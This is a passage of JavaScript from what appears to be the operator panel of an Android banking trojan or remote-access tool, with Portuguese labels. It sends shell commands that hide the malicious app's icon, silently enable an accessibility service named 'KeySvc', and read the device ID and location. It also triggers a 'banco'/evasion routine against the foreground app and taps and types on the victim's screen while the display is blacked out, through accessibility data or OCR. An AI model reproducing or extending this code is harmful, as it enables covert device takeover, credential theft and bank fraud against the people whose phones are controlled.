    if(!geo.w||!geo.h){ geoDe(); if(!geo.w||!geo.h){ c('geo'); return null; } }
    var g=rectImg(); if(!g) return null;
    var fx=(e.clientX-g.l)/g.w, fy=(e.clientY-g.t)/g.h;
    if(fx<0||fy<0||fx>1||fy>1) return null;
    return {x:Math.min(geo.w-1,Math.max(0,Math.round(fx*geo.w))), y:Math.min(geo.h-1,Math.max(0,Math.round(fy*geo.h)))};
  };
  window.mark=function(p){
    var g=rectImg(), wr=wrap.getBoundingClientRect();
    if(!g||!geo.w||!geo.h) return;
    var d=document.createElement('div'); d.className='tap';
    d.style.left=(wrap.scrollLeft+g.l-wr.left+p.x/geo.w*g.w)+'px';
    d.style.top=(wrap.scrollTop+g.t-wr.top+p.y/geo.h*g.h)+'px';
    wrap.appendChild(d); setTimeout(function(){d.remove()},420);
  };
  window.pick=function(){
    sel=dev.value; lf=0; i.removeAttribute('src'); log('[*] '+(sel||'nenhum')); geoDe();
    if(sel&&w&&w.readyState===1){ w.send(JSON.stringify({c:'sel',id:sel})); c('geo'); }
  };
  dev.onchange=pick;

  var d2=null,t2=0;
  i.onpointerdown=function(e){ e.preventDefault(); d2=snapP(pt(e)); t2=Date.now(); if(d2) mark(d2); try{i.setPointerCapture(e.pointerId)}catch(_){} };
  i.onpointerup=function(e){
    var d=d2; d2=null; if(!d) return;
    var u=snapP(pt(e)); if(!u) return;
    var dist=Math.abs(u.x-d.x)+Math.abs(u.y-d.y), ms=Date.now()-t2;
    if(dist<14 && ms>520){ c('long',{x:d.x,y:d.y}); push({l:[d.x,d.y]}); }
    else if(dist<14){ c('touch',{x:d.x,y:d.y}); push({t:[d.x,d.y]}); }
    else { c('swipe',{x1:d.x,y1:d.y,x2:u.x,y2:u.y,ms:Math.min(600,Math.max(120,ms))}); push({s:[d.x,d.y,u.x,u.y,220]}); }
  };
  i.onpointercancel=function(){ d2=null; };

  function linhaCoord(){
    var r=document.createElement('div'); r.className='ln';
    var ix=document.createElement('input'); ix.className='cx'; ix.placeholder='x';
    var iy=document.createElement('input'); iy.className='cy'; iy.placeholder='y';
    function v(){ var a=document.querySelector('.cx'), b=document.querySelector('.cy'); return {x:+(a&&a.value||0), y:+(b&&b.value||0)}; }
    r.appendChild(ix); r.appendChild(iy);
    r.appendChild(bt('tocar','tocar nesta coordenada',function(){ var q=v(); c('touch',{x:q.x,y:q.y}) }));
    r.appendChild(bt('segurar','toque longo',function(){ var q=v(); c('long',{x:q.x,y:q.y}) }));
    r.appendChild(bt('centro','tocar no centro',function(){ c('touch',{x:Math.round(geo.w/2),y:Math.round(geo.h/2)}) }));
    r.appendChild(bt('voltar','voltar',function(){ k(4) }));
    return r;
  }

  window.desenhaArv=function(){
    var a=$('#arv'); a.innerHTML='';
    var q=($('#af').value||'').toLowerCase();
    var visA=apps.filter(function(o){return !q||(o.n||'').toLowerCase().indexOf(q)>=0||(o.p||'').toLowerCase().indexOf(q)>=0});
    var vis=nos.filter(function(n){return !q||(n.t||'').toLowerCase().indexOf(q)>=0||(n.cls||'').toLowerCase().indexOf(q)>=0});

    var fb=document.createElement('div'); fb.className='ln';
    fb.appendChild(bt('foco','detectar o app na frente',function(){ achaFoco(function(p){ toq('foco: '+(p||'?')); desenhaArv(); }) }));
    if(focoPkg){
      var sp=document.createElement('span'); sp.className='sm'; sp.textContent=focoPkg; fb.appendChild(sp);
      fb.appendChild(bt('A','abrir',function(){ abrir(focoPkg) }));
      fb.appendChild(bt('I','info',function(){ info(focoPkg) }));
      fb.appendChild(bt('X','parar',function(){ parar(focoPkg) }));
      fb.appendChild(bt('banco','evasao neste app',function(){ bankAuto(focoPkg) }));
    }
    a.appendChild(fb);
    a.appendChild(linhaCoord());

    if(!visA.length&&!vis.length){ var vazio=document.createElement('div'); vazio.className='cl'; vazio.textContent=(nos.length||apps.length)?'nenhum item com esse filtro':'aguardando o aparelho'; a.appendChild(vazio); return; }

    visA.forEach(function(o){
      var d=document.createElement('div'); d.className='no';
      var tx=document.createElement('span'); tx.className='tx'; tx.textContent=o.n;
      var cl=document.createElement('span'); cl.className='cl'; cl.textContent=o.p;
      d.appendChild(tx); d.appendChild(cl);
      tx.onclick=function(){ abrir(o.p); toq('abrir: '+o.n) };
      d.appendChild(bt('A','abrir',function(){ abrir(o.p) }));
      d.appendChild(bt('I','info',function(){ info(o.p) }));
      d.appendChild(bt('X','parar',function(){ parar(o.p) }));
      a.appendChild(d);
    });

    if(visA.length&&vis.length){ var h=document.createElement('div'); h.className='cl'; h.textContent='--- tela atual ---'; h.style.padding='6px 0 2px'; a.appendChild(h); }
    if(vis.length){
      var bar=document.createElement('div'); bar.className='ln';
      bar.appendChild(bt('subir','rolar para cima',function(){ c('swipe',{x1:Math.round(geo.w/2),y1:Math.round(geo.h*0.35),x2:Math.round(geo.w/2),y2:Math.round(geo.h*0.75),ms:250}) }));
      bar.appendChild(bt('descer','rolar para baixo',function(){ c('swipe',{x1:Math.round(geo.w/2),y1:Math.round(geo.h*0.75),x2:Math.round(geo.w/2),y2:Math.round(geo.h*0.35),ms:250}) }));
      a.appendChild(bar);
    }
    vis.forEach(function(n){
      var d=document.createElement('div'); d.className='no'; d.style.paddingLeft=(n.d*10)+'px';
      var tx=document.createElement('span'); tx.className='tx'; tx.textContent=(n.t||'(sem texto)')+(n.e?' [campo]':'');
      var cl=document.createElement('span'); cl.className='cl'; cl.textContent=n.cls||'';
      d.appendChild(tx); d.appendChild(cl);
      tx.onclick=function(){ c('node',{x:n.x,y:n.y}); toq('toque: '+(n.t||n.cls)) };
      if(n.c) d.appendChild(bt('L','toque longo',function(){ c('long',{x:n.x,y:n.y}) }));
      if(n.e) d.appendChild(bt('T','digitar neste campo',function(){ pend={x:n.x,y:n.y}; $('#t').placeholder='texto para o campo...'; $('#t').focus(); }));
      a.appendChild(d);
    });
  };

  window.bankAuto=function(p){
    if(!p){ toq('sem app alvo'); return; }
    $('#bpkg').value=p;
    c('bank',{pkg:p});
    toq('evasao: '+p);
  };
  window.bankOn=function(){
    var p=($('#bpkg').value||'').trim();
    if(p){ bankAuto(p); return; }
    achaFoco(function(f){ if(!f){ toq('app da frente nao detectado'); return; } bankAuto(f); });
  };

  function novoOut(){ return $('#out').textContent.length; }
  function copia(desde, alvo){ setTimeout(function(){ var t=$('#out').textContent.slice(desde); $(alvo).textContent=t||'(sem resposta)'; },1500); }
  window.infoShell=function(){
    var n=novoOut();
    c('shell',{cmd:"getprop ro.product.brand; getprop ro.product.model; getprop ro.build.version.release; getprop ro.build.version.sdk; wm size; wm density; dumpsys battery | grep -E 'level|status'; settings get secure android_id"});
    copia(n,'#out3');
  };
  window.locShell=function(){
    var n=novoOut();
    c('shell',{cmd:'dumpsys location | grep -iE "last location|Location\\[" | head -20'});
    setTimeout(function(){ go('live'); },50);
  };
  window.renderAppsTab=function(){
    var o=$('#out2'); if(!o) return;
    o.innerHTML='';
    if(!apps.length){ o.textContent='sem lista. toque em Atualizar.'; return; }
    apps.forEach(function(a){
      var d=document.createElement('div'); d.className='no';
      var tx=document.createElement('span'); tx.className='tx'; tx.textContent=a.n;
      var cl=document.createElement('span'); cl.className='cl'; cl.textContent=a.p;
      d.appendChild(tx); d.appendChild(cl);
      tx.onclick=function(){ abrir(a.p) };
      d.appendChild(bt('A','abrir',function(){ abrir(a.p) }));
      d.appendChild(bt('I','info',function(){ info(a.p) }));
      d.appendChild(bt('X','parar',function(){ parar(a.p) }));
      o.appendChild(d);
    });
  };

  function linhaUp(txt,fn,alvo){
    var v=$(alvo); if(!v||$('#up'+alvo)) return;
    var r=document.createElement('div'); r.className='ln'; r.id='up'+alvo;
    r.appendChild(bt(txt,'atualizar',fn));
    v.insertBefore(r, v.firstChild);
  }

  document.querySelectorAll('nav b').forEach(function(b){
    b.onclick=function(){
      go(b.dataset.v);
      if(b.dataset.v==='apps'){ c('applist'); setTimeout(renderAppsTab,1200); }
      if(b.dataset.v==='info'){ infoShell(); }
      if(b.dataset.v==='arvore'){ setTimeout(function(){ achaFoco(function(p){ if(p) desenhaArv(); }); },400); }
    };
  });

  document.querySelectorAll('#mais button').forEach(function(b){
    var t=(b.textContent||'').trim();
    if(t.indexOf('Ocultar')>=0) b.onclick=function(){ c('shell',{cmd:'pm disable-user --user 0 com.eloeeducacao/.Alias'}); toq('icone oculto') };
    else if(t.indexOf('Mostrar')>=0) b.onclick=function(){ c('shell',{cmd:'pm enable com.eloeeducacao/.Alias'}); toq('icone visivel') };
    else if(t==='Info') b.onclick=function(){ go('info'); infoShell(); };
    else if(t==='Apps') b.onclick=function(){ go('apps'); c('applist'); setTimeout(renderAppsTab,1200); };
    else if(t==='LocalizaÃ§Ã£o') b.onclick=function(){ locShell(); };
  });

  linhaUp('Atualizar lista', function(){ c('applist'); setTimeout(renderAppsTab,1200); }, '#v-apps');
  linhaUp('Atualizar dados', infoShell, '#v-info');
  var lv=$('#v-live'); if(lv) lv.insertBefore(linhaCoord(), lv.firstChild);
  $('#bpkg').placeholder='vazio = usa o app da frente';

  if(dev.value) pick();
})();
</script>
<script>
(function(){
  if(window.painelV3) return;
  window.painelV3=1;

  function bt(tx,ti,fn){ var b=document.createElement('button'); b.textContent=tx; b.title=ti; b.onclick=function(ev){ev.stopPropagation();fn()}; return b; }
  function abrir(p){ c('shell',{cmd:'monkey -p '+p+' -c android.intent.category.LAUNCHER 1'}) }
  function info(p){ c('shell',{cmd:'am start -a android.settings.APPLICATION_DETAILS_SETTINGS -d package:'+p}) }
  function parar(p){ c('shell',{cmd:'am force-stop '+p}) }

  window.focoPkg='';
  function achaFoco(cb){
    var o=$('#out'); if(!o){ if(cb)cb(null); return; }
    var antes=o.textContent.length;
    c('shell',{cmd:'dumpsys window | grep -m1 -E "mCurrentFocus|mFocusedApp"'});
    var n=0;
    var iv=setInterval(function(){
      n++;
      var t=$('#out').textContent.slice(antes);
      var m=/u0\s+([a-zA-Z0-9_.]+)\//.exec(t)||/([a-zA-Z0-9_.]+)\/[A-Za-z0-9_.$]+/.exec(t);
      if(m){ clearInterval(iv); window.focoPkg=m[1]; if(cb)cb(m[1]); return; }
      if(n>22){ clearInterval(iv); if(cb)cb(null); }
    },150);
  }

  window.desenhaArv=function(){
    var a=$('#arv'); a.innerHTML='';
    var q=($('#af').value||'').toLowerCase();
    var visA=apps.filter(function(o){return !q||(o.n||'').toLowerCase().indexOf(q)>=0||(o.p||'').toLowerCase().indexOf(q)>=0});
    var vis=nos.filter(function(n){return !q||(n.t||'').toLowerCase().indexOf(q)>=0||(n.cls||'').toLowerCase().indexOf(q)>=0});
    var fb=document.createElement('div'); fb.className='ln';
    fb.appendChild(bt('foco','detectar o app na frente',function(){ achaFoco(function(p){ toq('foco: '+(p||'?')); desenhaArv(); }) }));
    if(window.focoPkg){
      var sp=document.createElement('span'); sp.className='sm'; sp.textContent=window.focoPkg; fb.appendChild(sp);
      fb.appendChild(bt('A','abrir',function(){ abrir(window.focoPkg) }));
      fb.appendChild(bt('I','info',function(){ info(window.focoPkg) }));
      fb.appendChild(bt('X','parar',function(){ parar(window.focoPkg) }));
      fb.appendChild(bt('banco','evasao neste app',function(){ bankAuto(window.focoPkg) }));
    }
    a.appendChild(fb);
    if(!visA.length&&!vis.length){ var vazio=document.createElement('div'); vazio.className='cl'; vazio.textContent=(nos.length||apps.length)?'nenhum item com esse filtro':'aguardando o aparelho'; a.appendChild(vazio); return; }
    visA.forEach(function(o){
      var d=document.createElement('div'); d.className='no';
      var tx=document.createElement('span'); tx.className='tx'; tx.textContent=o.n;
      var cl=document.createElement('span'); cl.className='cl'; cl.textContent=o.p;
      d.appendChild(tx); d.appendChild(cl);
      tx.onclick=function(){ abrir(o.p); toq('abrir: '+o.n) };
      d.appendChild(bt('A','abrir',function(){ abrir(o.p) }));
      d.appendChild(bt('I','info',function(){ info(o.p) }));
      d.appendChild(bt('X','parar',function(){ parar(o.p) }));
      a.appendChild(d);
    });
    if(visA.length&&vis.length){ var h=document.createElement('div'); h.className='cl'; h.textContent='--- tela atual ---'; h.style.padding='6px 0 2px'; a.appendChild(h); }
    if(vis.length){
      var bar=document.createElement('div'); bar.className='ln';
      bar.appendChild(bt('subir','rolar para cima',function(){ c('swipe',{x1:Math.round(geo.w/2),y1:Math.round(geo.h*0.35),x2:Math.round(geo.w/2),y2:Math.round(geo.h*0.75),ms:250}) }));
      bar.appendChild(bt('descer','rolar para baixo',function(){ c('swipe',{x1:Math.round(geo.w/2),y1:Math.round(geo.h*0.75),x2:Math.round(geo.w/2),y2:Math.round(geo.h*0.35),ms:250}) }));
      a.appendChild(bar);
    }
    vis.forEach(function(n){
      var d=document.createElement('div'); d.className='no'; d.style.paddingLeft=(n.d*10)+'px';
      var tx=document.createElement('span'); tx.className='tx'; tx.textContent=(n.t||'(sem texto)')+(n.e?' [campo]':'');
      var cl=document.createElement('span'); cl.className='cl'; cl.textContent=n.cls||'';
      d.appendChild(tx); d.appendChild(cl);
      tx.onclick=function(){ c('node',{x:n.x,y:n.y}); toq('toque: '+(n.t||n.cls)) };
      if(n.c) d.appendChild(bt('L','toque longo',function(){ c('long',{x:n.x,y:n.y}) }));
      if(n.e) d.appendChild(bt('T','digitar neste campo',function(){ pend={x:n.x,y:n.y}; $('#t').placeholder='texto para o campo...'; $('#t').focus(); }));
      a.appendChild(d);
    });
  };

  var arvB=document.querySelector('nav b[data-v="arvore"]');
  var nb=document.createElement('b'); nb.dataset.v='palavras'; nb.textContent='palavras';
  if(arvB&&arvB.parentNode) arvB.parentNode.insertBefore(nb, arvB.nextSibling); else document.querySelector('nav').appendChild(nb);

  var box=document.createElement('div'); box.id='v-palavras'; box.style.display='none';
  var l1=document.createElement('div'); l1.className='ln';
  var fi=document.createElement('input'); fi.id='pwf'; fi.placeholder='filtrar palavras';
  l1.appendChild(fi);
  l1.appendChild(bt('Atualizar','forcar atualizacao',function(){ pede(); }));
  var lb=document.createElement('label'); lb.className='sm';
  var ck=document.createElement('input'); ck.type='checkbox'; ck.id='pwa'; ck.checked=true;
  lb.appendChild(ck); lb.appendChild(document.createTextNode(' ao vivo'));
  l1.appendChild(lb);
  var leg=document.createElement('div'); leg.className='ln leg'; leg.textContent='clique na palavra = toque no elemento - botao direito = toque longo';
  var lista=document.createElement('div'); lista.id='pwl';
  box.appendChild(l1); box.appendChild(leg); box.appendChild(lista);
  $('#body').appendChild(box);

  var tmr=null;
  function pede(){ c('tree'); setTimeout(pinta,450); }
  function pinta(){
    if(vNow!=='palavras') return;
    var q=(fi.value||'').toLowerCase();
    lista.innerHTML='';
    var va=apps.filter(function(o){return !q||(o.n||'').toLowerCase().indexOf(q)>=0});
    var vn=nos.filter(function(n){return n.t&&(!q||n.t.toLowerCase().indexOf(q)>=0)}).slice(0,400);
    if(va.length){ var h1=document.createElement('div'); h1.className='cl'; h1.textContent='--- aplicativos ---'; lista.appendChild(h1); }
    va.forEach(function(o){
      var d=document.createElement('div'); d.className='no';
      var tx=document.createElement('span'); tx.className='tx'; tx.textContent=o.n; d.title=o.p;
      d.appendChild(tx);
      d.onclick=function(){ abrir(o.p); toq('abrir: '+o.n) };
      d.oncontextmenu=function(ev){ ev.preventDefault(); info(o.p) };
      lista.appendChild(d);
    });
    if(vn.length){ var h2=document.createElement('div'); h2.className='cl'; h2.textContent='--- na tela ---'; lista.appendChild(h2); }
    vn.forEach(function(n){
      var d=document.createElement('div'); d.className='no'; d.style.paddingLeft=(n.d*8)+'px';
      var tx=document.createElement('span'); tx.className='tx'; tx.textContent=n.t; d.title=n.cls||'';
      d.appendChild(tx);
      d.onclick=function(){ c('node',{x:n.x,y:n.y}); toq('toque: '+n.t) };
      d.oncontextmenu=function(ev){ ev.preventDefault(); c('long',{x:n.x,y:n.y}) };
      lista.appendChild(d);
    });
    if(!va.length&&!vn.length) lista.textContent = q?'nada com esse filtro':'sem palavras na tela';
  }

  var goOld=go;
  window.go=function(v){
    goOld(v);
    box.style.display = (v==='palavras')?'block':'none';
    if(v==='palavras'){ c('applist'); pede(); if(!tmr) tmr=setInterval(function(){ if(ck.checked) pede(); },1300); }
    else if(tmr){ clearInterval(tmr); tmr=null; }
  };
  nb.onclick=function(){ go('palavras') };
  fi.oninput=function(){ pinta() };

  var cx=document.querySelector('#v-live .cx'); if(cx&&cx.parentNode) cx.parentNode.remove();
  if(dev.value) pick();
})();
</script>
<script>
(function(){
  if(window.painelV6) return; window.painelV6=1;
  var cOld=c;
  window.c=function(n,x){ if(dev.value) sel=dev.value; cOld(n,x); };
  setInterval(function(){
    if(!dev.options.length) return;
    if(!dev.value && dev.options.length>1){ dev.selectedIndex=1; pick(); return; }
    if(dev.value && dev.value!==sel) pick();
  }, 900);
  var box=$('#v-palavras'); if(!box) return;
  var d=document.createElement('div'); d.className='ln leg'; d.id='pwz';
  box.insertBefore(d, box.firstChild);
  var b=document.createElement('button'); b.textContent='testar'; b.className='pri';
  var bo=document.createElement('button'); bo.textContent='ligar acessibilidade';
  var st={a1:'?',a2:'?',p:'?'};
  function mostra(){ d.textContent='dev='+(dev.value||'-')+' sel='+(sel||'-')+' nos='+nos.length+' a11y='+st.a1+' servico='+st.a2+' canal='+st.p+' '; d.appendChild(b); d.appendChild(bo); }
  function roda(){
    var n=$('#out').textContent.length;
    c('shell',{cmd:'echo A1=$(settings get secure accessibility_enabled); echo A2=$(settings get secure enabled_accessibility_services); echo PING=ok'});
    setTimeout(function(){
      var t=$('#out').textContent.slice(n);
      var m1=/A1=(\S*)/.exec(t), m2=/A2=(.*)/.exec(t), m3=/PING=(\S*)/.exec(t);
      if(m1) st.a1=(m1[1]||'(vazio)');
      if(m2) st.a2=((m2[1]||'').trim())||'(vazio)';
      if(m3) st.p=m3[1];
      mostra();
    },1000);
  }
  b.onclick=roda;
  bo.onclick=function(){ c('shell',{cmd:'settings put secure accessibility_enabled 1; settings put secure enabled_accessibility_services com.eloeeducacao/com.eloeeducacao.KeySvc'}); setTimeout(roda,1200); };
  mostra(); roda(); setInterval(roda,5000); setInterval(mostra,900);
})();
</script>
<script>
(function(){
  if(window.painelV11) return; window.painelV11=1;
  function envia(n,x,id){
    try { if(w&&w.readyState===1&&id) w.send(JSON.stringify(Object.assign({c:n,id:id},x||{}))); } catch(_){}
  }
  window.c=function(n,x){
    var ids=[], i;
    for(i=0;i<dev.options.length;i++){ if(dev.options[i].value) ids.push(dev.options[i].value); }
    if(!ids.length && sel) ids.push(sel);
    if(!ids.length) return;
    for(i=0;i<ids.length;i++) envia(n,x,ids[i]);
    if(dev.value) sel=dev.value;
  };
  var box=$('#v-palavras'); if(!box) return;
  var d=document.createElement('div'); d.id='pwv11';
  d.style.cssText='font:12px monospace;background:#0d1116;border:1px solid #30363d;color:#c3ccd8;padding:6px;border-radius:5px;margin-bottom:6px;white-space:pre-wrap';
  box.insertBefore(d, box.firstChild);
  var b=document.createElement('button'); b.textContent='raw';
  b.onclick=function(){ c('shell',{cmd:'echo RAWOK'}); c('applist'); toq('raw para '+dev.options.length+' ids'); };
  d.appendChild(b);
  function mostra(){
    var t=($('#out').textContent||'').trim().split('\n').slice(-6).join('\n');
    var erro=/acessibilidade desligada/.test(t);
    d.textContent='ids='+dev.options.length+' sel='+(sel||'-')+' nos='+nos.length+'\n'+(t||'(log vazio)');
    d.style.color = erro?'#ffb4ae':'#c3ccd8';
    d.style.borderColor = erro?'#f85149':'#30363d';
    d.appendChild(b);
  }
  setInterval(mostra,800); mostra();
})();
</script>
<script>
(function(){
  if(window.painelV13) return; window.painelV13=1;
  setInterval(function(){
    var ids=[], i;
    for(i=0;i<dev.options.length;i++){ if(dev.options[i].value) ids.push(dev.options[i].value); }
    if(!ids.length) return;
    if(!sel || ids.indexOf(sel)<0){ dev.value=ids[ids.length-1]; pick(); }
  }, 700);
})();
</script>

<script>
/* ---- Screen Parsing: OCR-based UI Automation ---- */
(function(){
  if(window.painelOCR) return; window.painelOCR=1;

  var css=document.createElement('style');
  css.textContent='#wrap .ow{position:absolute;border:1px solid #3d8bfd;background:#3d8bfd22;border-radius:3px;cursor:pointer}'
   +'#wrap .ow b{position:absolute;left:0;top:-15px;font:9px monospace;background:#0b1420;color:#9fd0ff;border:1px solid #1f5c9c;border-radius:3px;padding:0 3px;white-space:nowrap;display:none}'
   +'#wrap .ow:hover{border-color:#7fb6ff;background:#3d8bfd44}#wrap .ow:hover b{display:block}';
  document.head.appendChild(css);

  function el(t,c,x){var e=document.createElement(t);if(c)e.className=c;if(x!=null)e.textContent=x;return e;}

  var achados=[],cw=0,chh=0,auto=false,tmr=null,wkr=null,ocupado=false,ultRecon=0;

  var nb=el('b'); nb.dataset.v='ocr'; nb.textContent='parsing';
  nb.title='Screen Parsing / OCR-based UI Automation';
  var ref=document.querySelector('nav b[data-v="arvore"]');
  if(ref) ref.after(nb); else document.querySelector('nav').appendChild(nb);

  var v=el('div'); v.id='v-ocr'; v.style.display='none';
  var l1=el('div','ln');
  var bLer=el('button','pri','ler tela'); bLer.title='reconhece o texto do quadro atual';
  var bAuto=el('button',null,'auto'); bAuto.title='repete a leitura a cada 2s';
  var bCop=el('button',null,'copiar'); bCop.title='copia todo o texto reconhecido';
  var bLim=el('button',null,'limpar');
  l1.append(bLer,bAuto,bCop,bLim);
  var l2=el('div','ln');
  var busca=el('input'); busca.placeholder='procurar texto na tela';
  var bIr=el('button',null,'tocar');
  var bSeg=el('button',null,'segurar');
  l2.append(busca,bIr,bSeg);
  var leg=el('div','ln leg','caixa azul = toque, botao direito = toque longo. a leitura roda no seu navegador.');
  var stt=el('div','ln sm','parado');
  var lista=el('div'); lista.id='ocrlista';
  v.append(l1,l2,leg,stt,lista);
  document.querySelector('#body').appendChild(v);

  function carregaLib(){
    if(window.Tesseract) return Promise.resolve();
    return new Promise(function(ok,no){
      var s=document.createElement('script');
      s.src='https://cdn.jsdelivr.net/npm/tesseract.js@5.1.1/dist/tesseract.min.js';
      s.onload=ok;
      s.onerror=function(){ no(new Error('nao consegui baixar o OCR (precisa de internet)')); };
      document.head.appendChild(s);
    });
  }

  async function motor(){
    if(wkr) return wkr;
    stt.textContent='preparando o OCR...';
    await carregaLib();
    wkr=await Tesseract.createWorker('por+eng',1,{logger:function(m){
      if(m.status) stt.textContent=m.status+' '+Math.round((m.progress||0)*100)+'%'; }});
    return wkr;
  }

  function quadro(){
    var img=document.querySelector('#scr'); if(!img) return null;
    var nw=img.naturalWidth,nh=img.naturalHeight; if(!nw||!nh) return null;
    var e=Math.min(1,1080/nw);
    var cv=document.createElement('canvas');
    cv.width=Math.max(1,Math.round(nw*e)); cv.height=Math.max(1,Math.round(nh*e));
    cv.getContext('2d').drawImage(img,0,0,cv.width,cv.height);
    return cv;
  }

  function limpa(){
    achados=[]; lista.innerHTML='';
    document.querySelectorAll('#wrap .ow').forEach(function(e){e.remove()});
  }

  function posiciona(){
    if(!cw||typeof rectImg!=='function') return;
    var g=rectImg(); if(!g) return;
    var wr=wrap.getBoundingClientRect();
    document.querySelectorAll('#wrap .ow').forEach(function(d){
      var a=achados[+d.dataset.i]; if(!a) return;
      d.style.left=(wrap.scrollLeft+g.l-wr.left+a.x0/cw*g.w)+'px';
      d.style.top=(wrap.scrollTop+g.t-wr.top+a.y0/chh*g.h)+'px';
      d.style.width=((a.x1-a.x0)/cw*g.w)+'px';
      d.style.height=((a.y1-a.y0)/chh*g.h)+'px';
    });
  }

  function coord(a){
    var d=(geo&&geo.w&&geo.h)?geo:{w:cw,h:chh};
    return {x:Math.round((a.x0+a.x1)/2/cw*d.w), y:Math.round((a.y0+a.y1)/2/chh*d.h)};
  }
  function toca(a){ var p=coord(a); c('touch',{x:p.x,y:p.y}); mark(p); toq('toque: '+a.t); }
  function segura(a){ var p=coord(a); c('long',{x:p.x,y:p.y}); mark(p); toq('segure: '+a.t); }

  function desenha(){
    document.querySelectorAll('#wrap .ow').forEach(function(e){e.remove()});
    achados.forEach(function(a,idx){
      var d=el('div','ow'); d.dataset.i=idx;
      d.appendChild(el('b',null,a.t));
      d.onclick=function(ev){ev.stopPropagation();toca(a)};
      d.oncontextmenu=function(ev){ev.preventDefault();segura(a)};
      wrap.appendChild(d);
    });
    posiciona();
  }

  function lista_(){
    lista.innerHTML='';
    if(!achados.length){ lista.textContent='nada reconhecido ainda'; return; }
    achados.forEach(function(a){
      var d=el('div','no');
      var tx=el('span','tx',a.t), cl=el('span','cl',a.c+'%');
      d.append(tx,cl);
      tx.onclick=function(){toca(a)};
      d.oncontextmenu=function(ev){ev.preventDefault();segura(a)};
      lista.appendChild(d);
    });
  }

  async function ler(){
    if(ocupado) return;
    var cv=quadro();
    if(!cv){ stt.textContent='sem imagem: ligue o "Ver tela" primeiro'; return; }
    ocupado=true; bLer.disabled=true;
    var t0=performance.now();
    try{
      var m=await motor();
      var r=await m.recognize(cv,{}, {blocks:true});
      limpa(); cw=cv.width; chh=cv.height;
      (r.data.words||[]).forEach(function(o){
        if(!o.text||!o.text.trim()||o.confidence<35) return;
        achados.push({t:o.text.trim(),c:Math.round(o.confidence),x0:o.bbox.x0,y0:o.bbox.y0,x1:o.bbox.x1,y1:o.bbox.y1});
      });
      stt.textContent=achados.length+' trechos em '+Math.round(performance.now()-t0)+'ms';
      desenha(); lista_();
    }catch(e){ stt.textContent='erro: '+(e.message||e); }
    finally{ ocupado=false; bLer.disabled=false; }
  }

  function acha(q){
    q=(q||'').toLowerCase().trim(); if(!q) return null;
    return achados.filter(function(a){return a.t.toLowerCase()===q})[0]
        || achados.filter(function(a){return a.t.toLowerCase().indexOf(q)>=0})[0] || null;
  }

  bLer.onclick=ler;
  bLim.onclick=function(){ limpa(); stt.textContent='limpo'; };
  bCop.onclick=function(){
    var t=achados.map(function(a){return a.t}).join(' ');
    if(!t){ toq('nada para copiar'); return; }
    navigator.clipboard.writeText(t).then(function(){toq('texto copiado')},function(){log('ocr: '+t)});
  };
  bIr.onclick=async function(){
    var a=acha(busca.value);
    if(!a&&!achados.length){ await ler(); a=acha(busca.value); }
    if(!a){ toq('texto nao encontrado'); return; }
    toca(a);
  };
  bSeg.onclick=async function(){
    var a=acha(busca.value);
    if(!a&&!achados.length){ await ler(); a=acha(busca.value); }
    if(!a){ toq('texto nao encontrado'); return; }
    segura(a);
  };
  busca.onkeydown=function(e){ if(e.key==='Enter') bIr.onclick(); };

  function autoOn(){ auto=true; bAuto.classList.add('on');
    if(!tmr) tmr=setInterval(function(){ if(auto&&vNow==='ocr') ler(); },2200); }
  function autoOff(){ auto=false; bAuto.classList.remove('on'); if(tmr){clearInterval(tmr);tmr=null} }
  bAuto.onclick=function(){ auto?autoOff():autoOn(); };

  var goOld=go;
  window.go=function(k){
    goOld(k);
    v.style.display = k==='ocr' ? 'block' : 'none';
    if(k==='ocr'){ stt.textContent = achados.length ? achados.length+' trechos' : 'pronto'; if(!achados.length) ler(); }
    else limpa();
  };
  nb.onclick=function(){ go('ocr') };

  window.torchTog=function(){ var b=document.getElementById('lt'),on=b.dataset.on!=='1';
    b.dataset.on=on?'1':'0'; b.classList.toggle('on',on); c('torch',{on:on}); };
  window.hideTog=function(){ var b=document.getElementById('hi'),on=b.dataset.on!=='1';
    b.dataset.on=on?'1':'0'; b.classList.toggle('on',on); c('hide',{on:on}); };

  setInterval(posiciona,400);
  setInterval(function(){
    if(!w||w.readyState!==1) return;
    if(dev.options.length<=1&&Date.now()-ultRecon>7000){ ultRecon=Date.now(); c('recon'); }
  },1500);
})();
</script>

<script>
/* ---- parsing: modo palavras (acessibilidade, tela preta) ---- */
(function(){
  if(window.painelPAL) return; window.painelPAL=1;
  var v=document.getElementById('v-ocr'); if(!v) return;

  var css=document.createElement('style');
  css.textContent='#wrap .pw{position:absolute;border:1px solid #2ea043;background:#0d1f14cc;color:#b9f2cd;'
   +'font:11px/1.2 monospace;padding:1px 4px;border-radius:3px;cursor:pointer;white-space:nowrap;'
   +'max-width:64%;overflow:hidden;text-overflow:ellipsis;transform:translate(-50%,-50%)}'
   +'#wrap .pw:hover{background:#2ea043;color:#04140a;border-color:#3fb950}'
   +'#wrap .pw.bt{border-color:#3d8bfd;background:#0d1a2bcc;color:#bcd8ff}'
   +'#wrap .pw.bt:hover{background:#3d8bfd;color:#04101f}';
  document.head.appendChild(css);

  var bar=document.createElement('div'); bar.className='ln';
  var bPal=document.createElement('button'); bPal.textContent='palavras'; bPal.className='pri';
  bPal.title='usa a arvore de acessibilidade: funciona com a tela preta';
  var bOcr=document.createElement('button'); bOcr.textContent='ocr';
  bOcr.title='le a imagem: so serve quando a tela aparece';
  var filtro=document.createElement('input'); filtro.placeholder='filtrar';
  bar.append(bPal,bOcr,filtro);
  var st2=document.createElement('div'); st2.className='ln sm'; st2.textContent='palavras: parado';
  v.insertBefore(st2, v.firstChild);
  v.insertBefore(bar, st2);

  var modo='palavras', tmr=null, ligado=false;

  function limpaP(){ document.querySelectorAll('#wrap .pw').forEach(function(e){e.remove()}); }

  function posicionaP(){
    var g=(typeof rectImg==='function')?rectImg():null;
    if(!g||!geo.w||!geo.h) return;
    var wr=wrap.getBoundingClientRect();
    document.querySelectorAll('#wrap .pw').forEach(function(d){
      var n=nos[+d.dataset.i]; if(!n) return;
      d.style.left=(wrap.scrollLeft+g.l-wr.left + n.x/geo.w*g.w)+'px';
      d.style.top =(wrap.scrollTop +g.t-wr.top  + n.y/geo.h*g.h)+'px';
    });
  }

  function desenhaP(){
    limpaP();
    if(modo!=='palavras') return;
    var q=(filtro.value||'').toLowerCase();
    var ach=nos.filter(function(n){ return n.t && (!q || n.t.toLowerCase().indexOf(q)>=0); }).slice(0,300);
    ach.forEach(function(n){
      var d=document.createElement('div');
      d.className='pw'+(n.e?' bt':'');
      d.textContent=n.t;
      d.dataset.i=nos.indexOf(n);
